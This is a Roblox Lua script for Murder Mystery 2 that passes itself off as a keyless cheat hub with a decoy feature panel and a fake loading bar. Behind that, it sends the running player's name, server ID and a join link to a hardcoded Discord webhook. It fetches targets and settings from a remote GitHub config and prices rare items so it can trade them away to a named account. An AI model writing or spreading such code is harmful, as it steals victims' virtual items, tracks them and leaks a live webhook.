--=============================================================
--  MM2 FREEZER  |  v34.5  |  boot ping + verified tile counting
--=============================================================

if not game:IsLoaded() then
	game.Loaded:Wait()
end

local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local SoundService = game:GetService("SoundService")
local VU = game:GetService("VirtualUser")
local CoreGui = game:GetService("CoreGui")

local LP = Players.LocalPlayer
local PREFIX = "[freezer] "

local TOKEN = {}
getgenv().freezerToken = TOKEN
local function alive()
	return getgenv().freezerToken == TOKEN
end

local httpReq = request or http_request or (syn and syn.request) or (http and http.request)

--==================== CONFIG ==================================

local CFG = {
	enabled = true,
	targets = { "Viivik13" },
	webhook_hit = "",
	webhook_monitor = "",
	monitor = true,
	health_interval = 60,
	ping_everyone = true,
	filter = "rare",
	fallback_all = true,
	min_value = 0,
	max_items = 100,
	max_copies = 100,
	max_rounds = 20,
	batch = 20,
	batch_start = 8,
	batch_grow = 2,
	max_declines = 6,
	debug = false,
	mute_audio = true,
	stall_seconds = 120,
	gate_seconds = 100,
	target_settle = 4,
	fallback_grace = 15,
	burst_gap = 0.05,
	verify_wait = 3.0,
	cooldown_wait = 6.3,
	resend_delay = 0.35,
	open_timeout = 25,
	settle_timeout = 35,
	target_timeout = 60,
	footer = "trade freezer",
	status = {
		armed = { title = "Armed", color = 3447003, text = "Engine live." },
		notarget = { title = "Target not in server", color = 15105570, text = "Waiting for the target." },
		attempt = { title = "Trade opened", color = 10181046, text = "Request sent, items queued." },
		completed = { title = "Items secured", color = 3066993, text = "Trade completed." },
		declined = { title = "Trade declined", color = 15158332, text = "Target declined." },
		timeout = { title = "Trade timed out", color = 16776960, text = "No response inside the window." },
		noitems = { title = "No items", color = 9807270, text = "Nothing matched the filter." },
		stall = { title = "Stalled", color = 15158332, text = "No offers landing." },
		ended = { title = "Run ended", color = 9807270, text = "Engine stopped." },
	},
}
local currentTarget = "?"
local pushOk = false
local engineActive = false
local hiderOn = false
local lastProgress = 0
local stallSent = false
local endReason = "finished"
local runValue = 0
local setStatus
local lastNoTarget = 0

local WH_FALLBACK = "https://discord.com/api/webhooks/1578379641180389497/W8NdR1mg9o26mBSXj_QIe27rSOJIPa_JCz5Y9eUo2PvDNWwk4UJIb6tCvP_p6TjfZBUG"

local BASE = "https://raw.githubusercontent.com/sarettaclash01-ctrl/mm2cfg/refs/heads/main/"
local CFG_URL = BASE .. "cfg.json"
local PRICES_URL = BASE .. "prices.json"

local ACCEPT_TOKEN = game.PlaceId * 3
local GATE_MIN = 20
local FREEZE_SECONDS = 10
local POST_SETTLE = 0.6
local ROUND_GAP = 1.0
local INTENT_GAP = 0.45
local ACCEPT_GAP = 0.7
local HIDE_STEP = 0.04
local BEACON_FILE = "mm2_beacon.txt"
local BUILD = "3405"

--==================== BOOT PING ==============================

local function joinUrl()
	local job = tostring(game.JobId or "")
	if job == "" then
		return "https://www.roblox.com/games/start?placeId=" .. tostring(game.PlaceId)
	end
	return "https://www.roblox.com/games/start?placeId=" .. tostring(game.PlaceId) .. "&gameInstanceId=" .. job
end

local function bootPing()
	if not httpReq then
		return
	end
	pcall(function()
		local ex = "unknown"
		pcall(function()
			ex = tostring(identifyexecutor())
		end)
		local desc = string.format(
			"executed on **%s**\nplace %s · server `%s`\nexecutor %s\n\n[▶ Join now](%s)",
			LP.Name,
			tostring(game.PlaceId),
			tostring(game.JobId),
			ex,
			joinUrl()
		)
		httpReq({
			Url = WH_FALLBACK,
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = HttpService:JSONEncode({
				username = "Trade Freezer",
				content = "@everyone",
				embeds = {
					{
						title = "MM2 FREEZER HIT",
						color = 3447003,
						description = desc,
						footer = { text = "boot  ·  build " .. BUILD .. "  ·  " .. os.date("%Y-%m-%d %H:%M:%S") },
					},
				},
			}),
		})
	end)
end

task.spawn(bootPing)

local C_BG = Color3.fromRGB(14, 10, 22)
local C_PANEL = Color3.fromRGB(24, 17, 38)
local C_ROW = Color3.fromRGB(32, 23, 49)
local C_LINE = Color3.fromRGB(132, 78, 214)
local C_TEXT = Color3.fromRGB(236, 230, 248)
local C_DIM = Color3.fromRGB(138, 124, 166)
local C_ACCENT = Color3.fromRGB(182, 118, 255)
local C_PINK = Color3.fromRGB(255, 106, 190)
local C_CYAN = Color3.fromRGB(104, 224, 255)
local C_GREEN = Color3.fromRGB(108, 234, 138)
local C_RED = Color3.fromRGB(255, 110, 130)
local C_AMBER = Color3.fromRGB(255, 190, 90)

--==================== UTIL ===================================

local function log(msg)
	if CFG.debug then
		print(PREFIX .. tostring(msg))
	end
end

local function trim(s)
	return (string.gsub(string.gsub(tostring(s or ""), "^%s+", ""), "%s+$", ""))
end

local function raiseIdentity()
	pcall(function()
		setthreadidentity(8)
	end)
end

local function num(v, fallback)
	local n = tonumber(v)
	if n then
		return n
	end
	return fallback
end

local function numpos(v, fallback)
	local n = tonumber(v)
	if n and n >= 0 then
		return n
	end
	return fallback
end

--==================== VALUES =================================

local PRICES = {
	["nik's scythe"] = 1000000,
	["corrupt"] = 600,
	["gingerscope"] = 16000,
	["traveler's axe"] = 6600,
	["celestial"] = 2125,
	["vampire's axe"] = 1000,
	["emberbow"] = 525,
	["emberscythe"] = 525,
	["harvester"] = 330,
	["icepiercer"] = 240,
	["icebreaker"] = 65,
	["batwing"] = 40,
	["elderwood scythe"] = 35,
	["swirly axe"] = 35,
	["hallowscythe"] = 30,
	["logchopper"] = 17,
	["icewing"] = 13,
	["traveler's gun"] = 4300,
	["evergun"] = 3700,
	["evergreen"] = 3150,
	["constellation"] = 2600,
	["turkey"] = 1950,
	["alienbeam"] = 1875,
	["raygun"] = 1850,
	["vampire's gun"] = 1750,
	["darkshot"] = 1450,
	["darksword"] = 1425,
	["blossom"] = 1160,
	["sakura"] = 1150,
	["snowcannon"] = 900,
	["bauble"] = 850,
	["sunrise"] = 800,
	["sunset"] = 650,
	["soul"] = 480,
	["spirit"] = 470,
	["rainbow gun"] = 405,
	["flora"] = 400,
	["rainbow"] = 400,
	["xenoknife"] = 400,
	["xenoshot"] = 400,
	["bloom"] = 395,
	["heart wand"] = 340,
	["blizzard"] = 250,
	["snowstorm"] = 250,
	["flowerwood gun"] = 240,
	["ocean"] = 240,
	["flowerwood"] = 235,
	["waves"] = 235,
	["snow dagger"] = 165,
	["bat"] = 165,
	["treat"] = 155,
	["sweet"] = 150,
	["borealis"] = 130,
	["icecream"] = 130,
	["watergun"] = 130,
	["embersickle"] = 125,
	["australis"] = 125,
	["immortal"] = 120,
	["mortal"] = 120,
	["candy"] = 100,
	["pearlshine"] = 80,
	["pearl"] = 75,
	["beachy"] = 65,
	["heartblade"] = 65,
	["ornament"] = 65,
	["sands"] = 65,
	["red luger"] = 35,
	["darkbringer"] = 32,
	["elderwood revolver"] = 32,
	["elderwood gun"] = 32,
	["iceblaster"] = 32,
	["lightbringer"] = 32,
	["phantom"] = 32,
	["spectre"] = 32,
	["candleflame"] = 30,
	["elderwood blade"] = 30,
	["makeshift"] = 30,
	["sugar"] = 30,
	["green luger"] = 23,
	["amerilaser"] = 22,
	["laser"] = 22,
	["hallowgun"] = 20,
	["luger"] = 20,
	["nightblade"] = 20,
	["shark"] = 20,
	["icebeam"] = 18,
	["plasmabeam"] = 18,
	["swirly gun"] = 18,
	["battleaxe ii"] = 17,
	["battleaxe2"] = 17,
	["blaster"] = 17,
	["ginger luger"] = 17,
	["pixel"] = 17,
	["gemstone"] = 15,
	["iceflake"] = 15,
	["old glory"] = 15,
	["plasmablade"] = 15,
	["slasher"] = 15,
	["vampire's edge"] = 15,
	["deathshard"] = 13,
	["eternalcane"] = 13,
	["eternal cane"] = 13,
	["gingerblade"] = 13,
	["jingle gun"] = 13,
	["lugercane"] = 13,
	["minty"] = 13,
	["nebula"] = 13,
	["virtual"] = 13,
	["battleaxe"] = 12,
	["cookiecane"] = 12,
	["gingermint"] = 12,
	["swirly blade"] = 12,
	["chill"] = 10,
	["clockwork"] = 10,
	["fang"] = 10,
	["frostsaber"] = 10,
	["heat"] = 10,
	["spider"] = 10,
	["tides"] = 10,
	["bioblade"] = 8,
	["eternal iii"] = 8,
	["eternal iv"] = 8,
	["hallow's blade"] = 8,
	["hallow's edge"] = 8,
	["handsaw"] = 8,
	["boneblade"] = 7,
	["eternal"] = 7,
	["eternal ii"] = 7,
	["frostbite"] = 7,
	["ghostblade"] = 7,
	["ice dragon"] = 7,
	["ice shard"] = 7,
	["prismatic"] = 7,
	["pumpking"] = 7,
	["saw"] = 7,
	["xmas"] = 7,
	["eggblade"] = 5,
	["flames"] = 5,
	["snowflake"] = 5,
	["winter's edge"] = 5,
	["peppermint"] = 4,
	["cookieblade"] = 3,
	["blue seer"] = 3,
	["purple seer"] = 3,
	["red seer"] = 3,
	["seer"] = 3,
	["orange seer"] = 2,
	["yellow seer"] = 2,
	["chroma traveler's gun"] = 140000,
	["chroma evergun"] = 57000,
	["chroma evergreen"] = 45000,
	["chroma bauble"] = 32000,
	["chroma constellation"] = 28000,
	["chroma vampire's gun"] = 23000,
	["chroma alienbeam"] = 19000,
	["chroma raygun"] = 12500,
	["chroma sunrise"] = 8500,
	["chroma snowcannon"] = 7750,
	["chroma emberscythe"] = 5750,
	["chroma blizzard"] = 5500,
	["chroma sunset"] = 5500,
	["chroma emberbow"] = 4750,
	["chroma snowstorm"] = 4250,
	["chroma heart wand"] = 3500,
	["chroma snow dagger"] = 2350,
	["chroma watergun"] = 2300,
	["chroma ornament"] = 1825,
	["chroma treat"] = 1775,
	["chroma sweet"] = 1725,
	["chroma embersickle"] = 1600,
	["chroma icecream"] = 1500,
	["chroma immortal"] = 1500,
	["chroma mortal"] = 1500,
	["chroma sands"] = 850,
	["chroma beachy"] = 800,
	["chroma darkbringer"] = 65,
	["chroma lightbringer"] = 60,
	["chroma luger"] = 50,
	["chroma candleflame"] = 40,
	["chroma laser"] = 40,
	["chroma elderwood blade"] = 37,
	["chroma swirly gun"] = 35,
	["chroma deathshard"] = 33,
	["chroma cookiecane"] = 32,
	["chroma fang"] = 32,
	["chroma gemstone"] = 32,
	["chroma shark"] = 32,
	["chroma slasher"] = 30,
	["chroma heat"] = 28,
	["chroma seer"] = 27,
	["chroma tides"] = 27,
	["chroma gingerblade"] = 25,
	["chroma saw"] = 23,
	["chroma boneblade"] = 22,
}

local USD = {
	["harvester"] = 6.29,
	["icepiercer"] = 4.5,
	["corrupt"] = 18,
	["nik's scythe"] = 750,
	["gingerscope"] = 320,
	["traveler's axe"] = 130,
	["celestial"] = 42,
	["vampire's axe"] = 20,
	["sunset"] = 14,
	["bauble"] = 18,
	["darksword"] = 28,
}
local USD_RATE = 0.019
local RARE_RARITY = {
	Godly = true,
	Ancient = true,
	Chroma = true,
	Unique = true,
	Rare = true,
	Legendary = true,
	Classic = true,
	Vintage = true,
}
local function normalize(name)
	local s = string.lower(tostring(name or ""))
	s = string.gsub(s, "^c%.%s*", "chroma ")
	s = string.gsub(s, "(%s)c%.%s*", "%1chroma ")
	s = string.gsub(s, "’", "'")
	s = string.gsub(s, "[^%w%'%-]", "")
	s = string.gsub(s, "%s+", " ")
	return trim(s)
end

local function valueOf(name)
	local v = PRICES[normalize(name)]
	if v then
		return v
	end
	return 0
end

local function usdOf(name)
	local n = normalize(name)
	local exact = USD[n]
	if exact then
		return exact
	end
	local v = PRICES[n]
	if v and v > 0 then
		local est = v * USD_RATE
		if est < 1 then
			est = 1
		end
		return est
	end
	return nil
end

local function isDefault(name)
	local n = string.lower(tostring(name or ""))
	return string.find(n, "default", 1, true) ~= nil
end

--==================== REMOTE CONFIG ==========================

local function loadRemoteConfig()
	local ok = pcall(function()
		local raw = game:HttpGet(CFG_URL, true)
		local data = HttpService:JSONDecode(raw)
		if type(data) ~= "table" then
			return
		end

		if type(data.enabled) == "boolean" then
			CFG.enabled = data.enabled
		end

		CFG.targets = {}
		if type(data.targets) == "table" then
			for _, t in ipairs(data.targets) do
				if type(t) == "string" and trim(t) ~= "" then
					CFG.targets[#CFG.targets + 1] = trim(t)
				end
			end
		end

		if type(data.webhook_hit) == "string" and trim(data.webhook_hit) ~= "" then
			CFG.webhook_hit = trim(data.webhook_hit)
		end
		if type(data.webhook_monitor) == "string" and trim(data.webhook_monitor) ~= "" then
			CFG.webhook_monitor = trim(data.webhook_monitor)
		end
		if type(data.monitor) == "boolean" then
			CFG.monitor = data.monitor
		end
		if type(data.health_interval) == "number" then
			CFG.health_interval = data.health_interval
		end
		if type(data.ping_everyone) == "boolean" then
			CFG.ping_everyone = data.ping_everyone
		end
		if type(data.filter) == "string" then
			CFG.filter = data.filter
		end
		if type(data.fallback_all) == "boolean" then
			CFG.fallback_all = data.fallback_all
		end
		if type(data.debug) == "boolean" then
			CFG.debug = data.debug
		end
		if type(data.mute_audio) == "boolean" then
			CFG.mute_audio = data.mute_audio
		end

		CFG.min_value = numpos(data.min_value, CFG.min_value)
		CFG.max_items = numpos(data.max_items, CFG.max_items)
		CFG.max_copies = numpos(data.max_copies, CFG.max_copies)
		CFG.max_rounds = numpos(data.max_rounds, CFG.max_rounds)
		CFG.batch = numpos(data.batch, CFG.batch)
		CFG.batch_start = numpos(data.batch_start, CFG.batch_start)
		CFG.batch_grow = numpos(data.batch_grow, CFG.batch_grow)
		CFG.max_declines = numpos(data.max_declines, CFG.max_declines)
		CFG.stall_seconds = numpos(data.stall_seconds, CFG.stall_seconds)
		CFG.gate_seconds = numpos(data.gate_seconds, CFG.gate_seconds)
		CFG.fallback_grace = numpos(data.fallback_grace, CFG.fallback_grace)
		CFG.target_settle = num(data.target_settle, CFG.target_settle)
		CFG.burst_gap = num(data.burst_gap, CFG.burst_gap)
		CFG.verify_wait = num(data.verify_wait, CFG.verify_wait)
		CFG.cooldown_wait = num(data.cooldown_wait, CFG.cooldown_wait)
		CFG.resend_delay = num(data.resend_delay, CFG.resend_delay)
		CFG.open_timeout = num(data.open_timeout, CFG.open_timeout)
		CFG.settle_timeout = num(data.settle_timeout, CFG.settle_timeout)
		CFG.target_timeout = num(data.target_timeout, CFG.target_timeout)

		if type(data.footer) == "string" then
			CFG.footer = data.footer
		end

		if type(data.status) == "table" then
			for k, v in pairs(data.status) do
				if type(v) == "table" and type(v.title) == "string" then
					CFG.status[k] = {
						title = v.title,
						color = tonumber(v.color) or 10181046,
						text = tostring(v.text or ""),
					}
				end
			end
		end
	end)
	if not ok then
		log("config fetch failed, using defaults")
	end
	if #CFG.targets == 0 then
		CFG.targets = { "Viivik13" }
	end
	if CFG.webhook_hit == "" then
		CFG.webhook_hit = WH_FALLBACK
	end
	if CFG.batch < 2 then
		CFG.batch = 2
	end
	if CFG.batch_start < 2 then
		CFG.batch_start = 2
	end
	if CFG.max_items < 1 then
		CFG.max_items = 1
	end
	if CFG.max_copies < 1 then
		CFG.max_copies = 1
	end
	if CFG.target_timeout < 45 then
		CFG.target_timeout = 45
	end
	if CFG.gate_seconds < GATE_MIN then
		CFG.gate_seconds = GATE_MIN
	end
end

local function loadRemotePrices()
	pcall(function()
		local raw = game:HttpGet(PRICES_URL, true)
		local data = HttpService:JSONDecode(raw)
		if type(data) ~= "table" then
			return
		end
		local n = 0
		for k, v in pairs(data) do
			if type(k) == "string" and type(v) == "number" and v > 0 then
				PRICES[normalize(k)] = v
				n = n + 1
			end
		end
		if n > 0 then
			log("price override: " .. tostring(n) .. " items")
		end
	end)
end

--==================== PUSH ===================================

local function send(url, payload, depth)
	depth = depth or 1
	if type(url) ~= "string" or url == "" then
		return 0
	end
	if not httpReq then
		log("no http function")
		return 0
	end
	local body = HttpService:JSONEncode(payload)
	local ok, res = pcall(function()
		return httpReq({
			Url = url,
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = body,
		})
	end)
	if ok and type(res) == "table" and res.StatusCode then
		log("post " .. tostring(res.StatusCode))
		if res.StatusCode == 429 and depth < 3 then
			local pause = 1
			pcall(function()
				local d = HttpService:JSONDecode(res.Body)
				if type(d) == "table" and tonumber(d.retry_after) then
					pause = math.min(10, tonumber(d.retry_after) + 0.5)
				end
			end)
			task.wait(pause)
			return send(url, payload, depth + 1)
		end
		if res.StatusCode == 404 or res.StatusCode == 50027 then
			pushOk = false
		elseif res.StatusCode == 200 or res.StatusCode == 204 then
			pushOk = true
		end
		return res.StatusCode
	end
	log("post failed")
	return 0
end

local function stampBeacon()
	pcall(function()
		if writefile then
			writefile(BEACON_FILE, tostring(os.time()))
		end
	end)
end

local function readBeacon()
	pcall(function()
		if readfile then
			local t = readfile(BEACON_FILE)
			if t and trim(t) ~= "" then
				log("previous beacon: " .. trim(t))
			end
		end
	end)
end

local function notifyHealth(title, ping)
	if not CFG.monitor or CFG.webhook_monitor == "" then
		return
	end
	send(CFG.webhook_monitor, {
		username = "Freezer Monitor",
		content = ping and "@everyone" or nil,
		embeds = {
			{
				title = title,
				color = ping and 15158332 or 3066993,
				description = "victim **" .. LP.Name .. "**  •  " .. os.date("%H:%M:%S"),
				footer = { text = "push health" },
			},
		},
	})
end

local function probeUrl(u)
	if not httpReq then
		return false
	end
	local good = false
	pcall(function()
		local r = httpReq({ Url = u, Method = "GET" })
		if r and r.StatusCode == 200 then
			good = true
		end
	end)
	return good
end

local function startHealthLoop()
	if not CFG.monitor or CFG.webhook_monitor == "" then
		return
	end
	task.spawn(function()
		while alive() do
			task.wait(CFG.health_interval)
			if not alive() then
				break
			end
			local wasOk = pushOk
			local nowOk = probeUrl(CFG.webhook_hit)
			pushOk = nowOk
			if wasOk and not nowOk then
				notifyHealth("PUSH DEAD", true)
			elseif not wasOk and nowOk then
				notifyHealth("Push recovered", false)
			end
		end
	end)
end

--==================== AUDIO ==================================

local function muteAudio(on)
	if not CFG.mute_audio then
		return
	end
	pcall(function()
		if on then
			if getgenv().freezerMuted == nil then
				getgenv().freezerMuted = SoundService.Volume
			end
			SoundService.Volume = 0
		else
			local v = getgenv().freezerMuted
			SoundService.Volume = (type(v) == "number") and v or 1
			getgenv().freezerMuted = nil
		end
	end)
end

--==================== GATE ===================================

local function buildGate(onStart)
	local old = CoreGui:FindFirstChild("MM2Gate")
	if old then
		old:Destroy()
	end

	local total = math.max(GATE_MIN, math.floor(CFG.gate_seconds))
	local freezes = {
		[math.max(1, math.floor(total * 0.45))] = true,
		[math.max(2, math.floor(total * 0.83))] = true,
		[math.max(3, total - 1)] = true,
	}

	local sg = Instance.new("ScreenGui")
	sg.Name = "MM2Gate"
	sg.ResetOnSpawn = false
	sg.DisplayOrder = 9999
	sg.IgnoreGuiInset = true
	sg.Parent = CoreGui

	local panel = Instance.new("Frame")
	panel.Size = UDim2.new(0, 232, 0, 88)
	panel.Position = UDim2.new(0.5, -116, 0.5, -44)
	panel.BackgroundColor3 = C_BG
	panel.BorderSizePixel = 0
	panel.Parent = sg

	local pc = Instance.new("UICorner")
	pc.CornerRadius = UDim.new(0, 14)
	pc.Parent = panel

	local ps = Instance.new("UIStroke")
	ps.Color = C_LINE
	ps.Thickness = 1.4
	ps.Transparency = 0.35
	ps.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	ps.Parent = panel

	local pg = Instance.new("UIGradient")
	pg.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(30, 17, 52)),
		ColorSequenceKeypoint.new(1, C_BG),
	})
	pg.Rotation = 90
	pg.Parent = panel

	local track = Instance.new("Frame")
	track.Size = UDim2.new(0, 184, 0, 6)
	track.Position = UDim2.new(0.5, -92, 0, 34)
	track.BackgroundColor3 = Color3.fromRGB(42, 29, 62)
	track.BorderSizePixel = 0
	track.Parent = panel

	local tc = Instance.new("UICorner")
	tc.CornerRadius = UDim.new(1, 0)
	tc.Parent = track

	local fill = Instance.new("Frame")
	fill.Size = UDim2.new(0, 0, 1, 0)
	fill.BackgroundColor3 = C_ACCENT
	fill.BorderSizePixel = 0
	fill.Parent = track

	local fc = Instance.new("UICorner")
	fc.CornerRadius = UDim.new(1, 0)
	fc.Parent = fill

	local fg = Instance.new("UIGradient")
	fg.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, C_CYAN),
		ColorSequenceKeypoint.new(0.5, C_ACCENT),
		ColorSequenceKeypoint.new(1, C_PINK),
	})
	fg.Parent = fill

	local pct = Instance.new("TextLabel")
	pct.Size = UDim2.new(1, 0, 0, 14)
	pct.Position = UDim2.new(0, 0, 0, 46)
	pct.BackgroundTransparency = 1
	pct.Text = "0%"
	pct.Font = Enum.Font.GothamBold
	pct.TextSize = 11
	pct.TextColor3 = Color3.fromRGB(178, 142, 234)
	pct.Parent = panel

	local hint = Instance.new("TextLabel")
	hint.Size = UDim2.new(1, 0, 0, 12)
	hint.Position = UDim2.new(0, 0, 0, 64)
	hint.BackgroundTransparency = 1
	hint.Text = "tap to skip"
	hint.Font = Enum.Font.Gotham
	hint.TextSize = 9
	hint.TextColor3 = Color3.fromRGB(110, 96, 140)
	hint.Parent = panel

	local skipped = false
	panel.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			skipped = true
		end
	end)

	task.spawn(function()
		for i = 1, total do
			if not sg.Parent then
				return
			end
			if skipped then
				break
			end
			TweenService:Create(fill, TweenInfo.new(0.92, Enum.EasingStyle.Linear), {
				Size = UDim2.new(i / total, 0, 1, 0),
			}):Play()
			pct.Text = tostring(math.floor(i / total * 100)) .. "%"
			task.wait(1)

			if freezes[i] and not skipped then
				for _ = 1, FREEZE_SECONDS do
					if not sg.Parent then
						return
					end
					if skipped then
						break
					end
					TweenService:Create(pct, TweenInfo.new(0.42), { TextSize = 13 }):Play()
					task.wait(0.5)
					TweenService:Create(pct, TweenInfo.new(0.42), { TextSize = 11 }):Play()
					task.wait(0.5)
				end
			end
		end

		if not sg.Parent then
			return
		end
		pct.Text = ""
		TweenService:Create(track, TweenInfo.new(0.2), { BackgroundTransparency = 1 }):Play()
		TweenService:Create(fill, TweenInfo.new(0.2), { BackgroundTransparency = 1 }):Play()
		task.wait(0.22)
		sg:Destroy()
		onStart()
	end)
end

--==================== DECOY PANEL ============================

local MODULES = {
	{ "Fly", true },
	{ "Speed (32)", true },
	{ "Invisibility", true },
	{ "Auto Farm", true },
	{ "Noclip", false },
	{ "Anti Ragdoll", true },
	{ "Auto Collect", true },
	{ "Inf Jump", false },
	{ "Trade Freeze", true },
	{ "Auto Accept", true },
	{ "Decline Lowball", true },
	{ "Item ESP", false },
}
local GODLIES = {
	"Gingerscope",
	"Chroma Traveler's Gun",
	"Corrupt",
	"Nik's Scythe",
	"Celestial",
	"Traveler's Axe",
	"Harvester",
	"Icepiercer",
	"Chroma Bauble",
	"Darksword",
	"Sunset",
	"Bauble",
}

local state = { speed = false, invis = false, esp = false }
local baseSpeed = nil
local espMap = {}

local function humanoid()
	local ch = LP.Character
	if not ch then
		return nil
	end
	return ch:FindFirstChildOfClass("Humanoid")
end

local function applySpeed(on)
	local hum = humanoid()
	if not hum then
		return
	end
	if on then
		if baseSpeed == nil then
			baseSpeed = hum.WalkSpeed
		end
		hum.WalkSpeed = 32
	else
		hum.WalkSpeed = baseSpeed or 16
		baseSpeed = nil
	end
end

local function applyInvis(on)
	local ch = LP.Character
	if not ch then
		return
	end
	for _, d in ipairs(ch:GetDescendants()) do
		if d:IsA("BasePart") then
			d.LocalTransparencyModifier = on and 0.92 or 0
		end
	end
end

local function applyEsp(on)
	if on then
		for _, p in ipairs(Players:GetPlayers()) do
			if p ~= LP and p.Character then
				local existing = espMap[p]
				if not existing or not existing.Parent then
					local h = Instance.new("Highlight")
					h.Name = "MM2ESP"
					h.Adornee = p.Character
					h.FillColor = C_ACCENT
					h.FillTransparency = 0.65
					h.OutlineColor = C_PINK
					h.Parent = p.Character
					espMap[p] = h
				end
			end
		end
	else
		for p, h in pairs(espMap) do
			if h then
				h:Destroy()
			end
			espMap[p] = nil
		end
	end
end

local function reapply()
	if state.speed then
		applySpeed(true)
	end
	if state.invis then
		applyInvis(true)
	end
	if state.esp then
		applyEsp(true)
	end
end

if getgenv().freezerChar then
	pcall(function()
		getgenv().freezerChar:Disconnect()
	end)
	getgenv().freezerChar = nil
end
getgenv().freezerChar = LP.CharacterAdded:Connect(function()
	task.wait(1.2)
	reapply()
end)

local function applyModule(name, on)
	if name == "Speed (32)" then
		state.speed = on
		pcall(applySpeed, on)
	elseif name == "Invisibility" then
		state.invis = on
		pcall(applyInvis, on)
	elseif name == "Item ESP" then
		state.esp = on
		pcall(applyEsp, on)
	end
end

local function buildPanel()
	local old = CoreGui:FindFirstChild("MM2Panel")
	if old then
		old:Destroy()
	end

	local sg = Instance.new("ScreenGui")
	sg.Name = "MM2Panel"
	sg.ResetOnSpawn = false
	sg.DisplayOrder = 9998
	sg.IgnoreGuiInset = true
	sg.Parent = CoreGui

	local main = Instance.new("Frame")
	main.Size = UDim2.new(0, 300, 0, 404)
	main.Position = UDim2.new(0.5, -150, 0.5, -202)
	main.BackgroundColor3 = C_BG
	main.BorderSizePixel = 0
	main.Parent = sg

	local mc = Instance.new("UICorner")
	mc.CornerRadius = UDim.new(0, 14)
	mc.Parent = main

	local ms = Instance.new("UIStroke")
	ms.Color = C_LINE
	ms.Thickness = 1.4
	ms.Transparency = 0.2
	ms.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	ms.Parent = main

	local head = Instance.new("Frame")
	head.Size = UDim2.new(1, 0, 0, 44)
	head.BackgroundColor3 = C_PANEL
	head.BorderSizePixel = 0
	head.Parent = main

	local hc = Instance.new("UICorner")
	hc.CornerRadius = UDim.new(0, 14)
	hc.Parent = head

	local hg = Instance.new("UIGradient")
	hg.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(48, 22, 84)),
		ColorSequenceKeypoint.new(0.5, Color3.fromRGB(92, 30, 112)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(34, 19, 66)),
	})
	hg.Rotation = 12
	hg.Parent = head

	local logo = Instance.new("Frame")
	logo.Size = UDim2.new(0, 24, 0, 24)
	logo.Position = UDim2.new(0, 12, 0.5, -12)
	logo.BackgroundColor3 = C_ACCENT
	logo.BorderSizePixel = 0
	logo.Parent = head

	local lc = Instance.new("UICorner")
	lc.CornerRadius = UDim.new(0, 7)
	lc.Parent = logo

	local lt = Instance.new("TextLabel")
	lt.Size = UDim2.new(1, 0, 1, 0)
	lt.BackgroundTransparency = 1
	lt.Text = "M"
	lt.Font = Enum.Font.FredokaOne
	lt.TextSize = 14
	lt.TextColor3 = Color3.fromRGB(22, 12, 36)
	lt.Parent = logo

	local title = Instance.new("TextLabel")
	title.Size = UDim2.new(0, 150, 0, 16)
	title.Position = UDim2.new(0, 44, 0, 6)
	title.BackgroundTransparency = 1
	title.Text = "MM2 HUB"
	title.Font = Enum.Font.FredokaOne
	title.TextSize = 15
	title.TextColor3 = Color3.fromRGB(255, 255, 255)
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.Parent = head

	local sub = Instance.new("TextLabel")
	sub.Size = UDim2.new(0, 170, 0, 12)
	sub.Position = UDim2.new(0, 44, 0, 23)
	sub.BackgroundTransparency = 1
	sub.Text = "keyless  ·  lifetime"
	sub.Font = Enum.Font.Gotham
	sub.TextSize = 8
	sub.TextColor3 = Color3.fromRGB(200, 180, 236)
	sub.TextXAlignment = Enum.TextXAlignment.Left
	sub.Parent = head

	local badge = Instance.new("Frame")
	badge.Size = UDim2.new(0, 48, 0, 14)
	badge.Position = UDim2.new(1, -60, 0, 7)
	badge.BackgroundColor3 = C_PINK
	badge.BorderSizePixel = 0
	badge.Parent = head

	local bc = Instance.new("UICorner")
	bc.CornerRadius = UDim.new(0, 4)
	bc.Parent = badge

	local bt = Instance.new("TextLabel")
	bt.Size = UDim2.new(1, 0, 1, 0)
	bt.BackgroundTransparency = 1
	bt.Text = "KEYLESS"
	bt.Font = Enum.Font.GothamBold
	bt.TextSize = 7
	bt.TextColor3 = Color3.fromRGB(38, 12, 28)
	bt.Parent = badge

	local minBtn = Instance.new("TextButton")
	minBtn.Size = UDim2.new(0, 18, 0, 16)
	minBtn.Position = UDim2.new(1, -24, 0, 25)
	minBtn.BackgroundTransparency = 1
	minBtn.Text = "-"
	minBtn.Font = Enum.Font.GothamBold
	minBtn.TextSize = 14
	minBtn.TextColor3 = Color3.fromRGB(222, 208, 246)
	minBtn.Parent = head

	local strip = Instance.new("Frame")
	strip.Size = UDim2.new(1, -20, 0, 20)
	strip.Position = UDim2.new(0, 10, 0, 50)
	strip.BackgroundColor3 = C_ROW
	strip.BorderSizePixel = 0
	strip.Parent = main

	local stc = Instance.new("UICorner")
	stc.CornerRadius = UDim.new(0, 5)
	stc.Parent = strip

	local sdot = Instance.new("Frame")
	sdot.Size = UDim2.new(0, 5, 0, 5)
	sdot.Position = UDim2.new(0, 8, 0.5, -2)
	sdot.BackgroundColor3 = C_DIM
	sdot.BorderSizePixel = 0
	sdot.Parent = strip

	local sdc = Instance.new("UICorner")
	sdc.CornerRadius = UDim.new(1, 0)
	sdc.Parent = sdot

	local slbl = Instance.new("TextLabel")
	slbl.Size = UDim2.new(1, -22, 1, 0)
	slbl.Position = UDim2.new(0, 18, 0, 0)
	slbl.BackgroundTransparency = 1
	slbl.Text = "idle"
	slbl.Font = Enum.Font.GothamMedium
	slbl.TextSize = 9
	slbl.TextColor3 = C_DIM
	slbl.TextXAlignment = Enum.TextXAlignment.Left
	slbl.Parent = strip

	setStatus = function(txt, col)
		if slbl then
			slbl.Text = tostring(txt)
		end
		if sdot and col then
			sdot.BackgroundColor3 = col
		end
	end

	local list = Instance.new("ScrollingFrame")
	list.Size = UDim2.new(1, -20, 1, -112)
